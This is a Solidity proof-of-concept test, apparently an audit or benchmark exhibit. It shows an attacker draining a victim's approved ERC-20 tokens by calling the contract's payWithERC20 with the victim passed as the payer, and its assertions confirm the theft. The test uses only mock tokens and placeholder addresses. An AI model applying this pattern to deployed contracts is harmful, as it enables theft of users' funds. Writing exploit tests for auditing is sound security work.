// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_580_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupVictim(victim);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive drained tokens");
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim balance did not decrease");
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);
    }
}
